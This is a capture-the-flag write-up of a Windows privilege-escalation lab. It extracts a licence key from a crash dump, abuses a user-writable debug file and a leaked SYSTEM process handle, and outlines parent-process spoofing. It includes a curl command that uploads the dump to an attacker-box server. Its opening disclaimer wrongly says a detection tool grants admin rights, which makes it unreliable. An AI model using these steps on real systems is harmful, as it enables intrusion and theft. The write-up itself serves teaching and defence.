**Author:** Pruthvi

**Category:** Windows Reverse Engineering + Privilege Escalation

**Difficulty:** Medium

**Status:** Authorized testing on my own TryHackMe instance (lab environment)

> ⚠️ **Disclaimer:** Listen if you fail to get `NT/AUTHORITY SYSTEM` don’t worry, just run this exe on target machine cause it is very good to catch this leak `.dll` so download exe from github and run, you will become ADMIN means NT/AUTHORITY stuff. Git Repo name is “https://github.com/lab52io/LeakedHandlesFinder” Check it and all the best, good luck!
> 

## 0. Who this is for

This is written for someone fairly new to CTFs. Before each technical step I explain **what it is** and **why we're doing it**, not just the raw command. New terms get a one-line, plain-English explanation the first time they appear. This isn't a deep-dive reverse-engineering paper — it covers the main stuff you need to actually solve the room and understand *why* it works.

---

## 1. The Scenario

An outside contractor used to look after some of the Cypher Creek District's admin jump boxes, including `TBL-JUMP-01`. His contract ended, and now the District is reviewing everything he touched. The problem: when staff tried the machine's local Administrator password, it didn't work — nobody changed it, it just doesn't match anymore. The only working login left is a plain, non-admin user account.

**Our goal, in order:**

1. Recover the monitoring agent's licence key (this is the **user flag**).
2. Work out what the "Device Health" agent actually does.
3. Find a way to make the agent do something it shouldn't.
4. Ride that mistake all the way to `NT AUTHORITY\SYSTEM` (this gets you the **root flag**).

You connect over RDP as the standard user. WinDbg, Sysinternals, and System Informer are already installed on the box, so no tool setup is needed.

---

## 2. Recovering the Licence Key (User Flag)

First question: where would a sloppy contractor leave secrets lying around? Answer: in a **crash dump**.

A crash dump (`.dmp` file) is a snapshot of a process's entire memory at the moment it crashed (or was deliberately dumped). If a program was handed a secret — like a licence key — as an **environment variable**, that secret sits in plain text inside the dump, because environment variables live in the process's memory (specifically a structure called the PEB, or Process Environment Block).

Look under:

```
C:\ProgramData\Timberline Systems\Device Health
```

You'll find a `crashdumps` folder containing something like `svchost.exe.<PID>.dmp` — a dump of the agent's service process, which runs as SYSTEM.

**Copy the dump to your attack machine.** Since the box is isolated, the easiest path is through the RDP shared drive, or by uploading it from the target to your AttackBox with a small Python HTTP upload server:

```powershell
# On the target (Command Prompt), copy the dump somewhere handy first
copy "svchost.exe.<PID>.dmp" "%USERPROFILE%\Desktop\"
```

```bash
# On your AttackBox: stand up a server that accepts uploads
python3 -m pip install uploadserver --break-system-packages
python3 -m uploadserver 8000
```

```powershell
# Back on the target, push the file to your AttackBox
curl -X POST -F "files=@%USERPROFILE%\Desktop\svchost.exe.<PID>.dmp" http://<ATTACKBOX_IP>:8000/upload
```

**Now pull the licence key out of the dump.** Windows strings are usually UTF-16LE ("wide" strings, two bytes per character), so a normal `strings` scan misses them unless you tell it to look for wide text:

```bash
strings -el svchost.exe.<PID>.dmp | grep -i -C 3 "TDHA_LICENCE_KEY"
```

- `strings` — pulls readable text out of a binary file.
- `-el` — look for 16-bit little-endian (wide/UTF-16LE) text, which is how Windows stores most strings in memory.
- `grep -i -C 3` — case-insensitive search, showing 3 lines of context around any match.

The value sitting next to `TDHA_LICENCE_KEY=` is your **user flag**.

> If `strings` doesn't find it, open the dump in **WinDbg** instead and inspect the environment block directly with the `!peb` command — it prints the process's environment variables (and a lot more) in a structured way.
> 

---

## 3. Reversing the Agent — What Does It Actually Do?

The service is called `TimberlineDHS`, and it runs inside a shared `svchost.exe` host (started with `-k TimberlineGroup`). The actual logic lives in a file called `TimberlineHealthCore.dll` — its **ServiceDll**.

That DLL is locked down with restrictive file permissions (ACLs) on disk, so a standard user can't just copy it off and open it in a disassembler. **But it doesn't need to be.** The DLL is already loaded into memory, and the crash dump captured that memory too.

This is the same idea the Stack Overflow thread on extracting a DLL from a memory dump describes, and it's worth understanding in plain terms:

1. A memory dump stores a `ModuleListStream` — basically a table of every DLL that was loaded, along with its base address in memory.
2. It also stores a `Memory64` stream — the actual raw memory contents.
3. Using the DLL's base address, you carve out the matching chunk of the `Memory64` stream. That gives you the DLL's bytes **as they were laid out in memory**.
4. The catch: a file on disk and a loaded module in memory are organized differently (sections aren't at the same offsets). So before a disassembler can parse it properly, you fix up the PE section headers so `PointerToRawData = VirtualAddress` for each section — this tells the disassembler "read this section from this offset," matching how it's laid out in memory rather than on disk.
5. Once that's patched, tools like `radare2` or Ghidra can load and analyze it normally:

```bash
r2 -n -m <module_base> -c 'aaa; afl' core_fixed.dll
```

Reversing the worker loop shows the agent, roughly every 3 seconds:

1. Reads a config file, `agent.conf`.
2. Finds the currently logged-in user's session.
3. Launches `TimberlineHealthTray.exe` into that user's session.

The interesting part is a function that acts like a **debug switch**. It isn't checking a registry key or a config flag — it's just checking whether a specific log file exists:

```c
// Simplified: the "debug switch" is really just a file-existence check
HANDLE h = CreateFileW(L"...\\Device Health\\logs\\TDHADEBUG.log",
                        GENERIC_READ, ..., OPEN_EXISTING, 0, NULL);
if (h != INVALID_HANDLE_VALUE) { CloseHandle(h); return 1; } // debug mode ON
return 0;
```

When that file exists, the service relaunches the tray app in **support mode**, with a `/debug` flag.

---

## 4. Flipping the Switch

If the "switch" is just a file's existence, the question becomes: can a standard user create that file?

Check the folder's permissions:

```powershell
icacls "C:\ProgramData\Timberline Systems\Device Health\logs"
```

If you see something like `BUILTIN\Users:(RX,WD)` — that `WD` means **write data / add file**. Standard users are allowed to create new files in that folder, even though they can't touch the locked-down DLL.

So, as your normal low-privilege user:

```powershell
New-Item "C:\ProgramData\Timberline Systems\Device Health\logs\TDHADEBUG.log" -Force
```

Within the next health-check cycle, the SYSTEM service notices the file, flips into support mode, and relaunches the tray as `TimberlineHealthTray.exe /debug`. You'll see the tray's menu now says **Support mode: On**.

Think about what just happened: a file a standard user is allowed to create just changed the behaviour of a process running as SYSTEM. That's the whole bug, in one sentence.

> **Gotcha:** don't expect the debug log file to actually contain anything useful — it stays empty. The real payoff isn't in the log. It's what happens to the *process* that gets spawned next.
> 

---

## 5. Spotting the Leak — A Handle Handed Down

This is the part the room is named after, and it's also exactly what the HackTricks "leaked handle exploitation" page and the LeakedHandlesFinder tool are about: a privileged process accidentally gives a lower-privileged process a usable handle to itself.

**Some quick background, in plain English:**

- A **handle** is just a reference a process uses to point at some Windows object — a file, a registry key, or (importantly here) another process.
- Handles can be marked **inheritable**. If a process creates a *child* process with `bInheritHandles = TRUE`, the child automatically gets copies of every inheritable handle the parent was holding at that moment — even ones that have nothing to do with the child.
- Normally this is harmless, because most processes don't hold powerful handles to other things. But here, the SYSTEM service is holding a full-access handle to **its own process** (`svchost.exe`) when it spawns the `/debug` tray — and it spawns that tray with inheritance switched on.

Result: the tray process — running as your medium-integrity standard user — inherits a `PROCESS_ALL_ACCESS` handle to a SYSTEM process.

**To see it yourself:**

1. Open **System Informer** (the modern successor to Process Explorer).
2. Find `TimberlineHealthTray.exe` and open its **Handles** tab.
3. Untick **Hide unnamed handles** (process handles usually don't have a "name," so they're hidden by default).
4. Look for a `Process` type handle pointing at `svchost.exe`, with **Granted access: Full control**.

If you wanted to do this in an automated way instead of eyeballing it in System Informer, this is exactly the kind of thing **LeakedHandlesFinder** is built to spot — it watches running processes in real time and flags inherited handles along with exploitability hints, which is handy for faster triage on a real engagement.

---

## 6. Escalating to SYSTEM — Parent-Process Spoofing

Having a full-access handle to a SYSTEM process sounds like instant game-over, but the obvious move doesn't work here. Token-stealing techniques like `CreateProcessWithTokenW` need `SeImpersonatePrivilege` or `SeAssignPrimaryTokenPrivilege` on your own token — and the tray's token doesn't have either.

Fortunately, there's a second technique that needs much less: **parent-process spoofing**. It only requires `PROCESS_CREATE_PROCESS` access to the handle — and "Full control" already includes that right.

**The idea:** when you create a new process and explicitly tell Windows "use this other process as the parent," Windows copies the **security token** from that specified parent onto the new process. If the parent you specify is a SYSTEM process, your new process becomes SYSTEM too.

**The steps, at a high level:**

1. Open the tray process with `PROCESS_DUP_HANDLE` access (this lets you copy its handles).
2. Use `NtQuerySystemInformation` (`SystemHandleInformation`) to find the exact handle value inside the tray that points at `svchost.exe`.
3. Call `DuplicateHandle()` to copy that handle into your own process.
4. Create a new process (e.g. `cmd.exe`) using `CreateProcess`, with the `PROC_THREAD_ATTRIBUTE_PARENT_PROCESS` attribute set to your duplicated `svchost.exe` handle.

A minimal way to do this on the box is a small PowerShell script that uses `Add-Type` to define the Win32 API calls (`OpenProcess`, `DuplicateHandle`, `CreateProcess`, `UpdateProcThreadAttribute`) and then wires the four steps above together, finishing with something like:

```powershell
# Outline only — fill in with the Win32 calls above
[Helper]::Run(<tray_pid>, <svchost_pid>, 'cmd.exe /c "whoami > C:\Temp\proof.txt"')
```

If it worked, `proof.txt` reads `nt authority\system`. From there you have a SYSTEM shell and can read the root flag off the Administrator's desktop.

The service, quite literally, handed its own process down to you — hence the room's name.

---

## 7. Lessons Learned (Defensive Takeaways)

- **Secrets live in crash dumps.** A process's environment block is captured verbatim in any full memory dump. Never pass licence keys, API keys, or credentials to a privileged process as an environment variable — and restrict who can read dump files.
- **A file-existence check is a weak privilege boundary.** If low-privilege users can create a file in a folder, that file should never be allowed to change what a SYSTEM process does.
- **Don't spawn low-privilege children with handle inheritance on, while holding privileged handles.** Inheritable handles leak downward to every child, whether you meant to share them or not. Use `PROC_THREAD_ATTRIBUTE_HANDLE_LIST` to hand over only the specific handles you intend to, or disable inheritance entirely.
- **A full-control handle to a SYSTEM process is effectively game over**, even without `SeImpersonatePrivilege` — parent-process spoofing only needs `PROCESS_CREATE_PROCESS`. When auditing a box, check handle grants, not just token privileges.
- **"Locked down on disk" isn't the same as "unreadable."** The DLL's ACLs didn't matter once it was mapped into a crash dump a standard user could copy.

---

## 8. Tools Used

| Tool | Purpose |
| --- | --- |
| `strings` (`-el` flag) | Pull wide/UTF-16LE strings (the licence key) out of the crash dump |
| WinDbg (`!peb`) | Inspect a process's environment block directly inside a dump |
| `radare2` / Ghidra | Disassemble the carved-out service DLL |
| `icacls` | Check folder permissions (spot the writable `logs` folder) |
| System Informer | Inspect a process's handles and spot the leaked SYSTEM handle |
| LeakedHandlesFinder | Automated detection of inherited/leaked process handles |
| PowerShell + `Add-Type` | Call the Win32 APIs needed for parent-process spoofing |

---

## References

- TryHackMe: Advent of Cyber 2026 — https://tryhackme.com/room/adventofcyber26
- LeakedHandlesFinder — https://github.com/lab52io/LeakedHandlesFinder
- HackTricks: Leaked Handle Exploitation — https://hacktricks.wiki/en/windows-hardening/windows-local-privilege-escalation/leaked-handle-exploitation.html
- Stack Overflow: Extracting a DLL from a memory dump — https://stackoverflow.com/questions/1643915/how-can-i-extract-dll-file-from-memory-dump
- Microsoft Learn: Handle inheritance — https://learn.microsoft.com/en-us/windows/win32/sysinfo/handle-inheritance
- Microsoft Learn: UpdateProcThreadAttribute — https://learn.microsoft.com/en-us/windows/win32/api/processthreadsapi/nf-processthreadsapi-updateprocthreadattribute
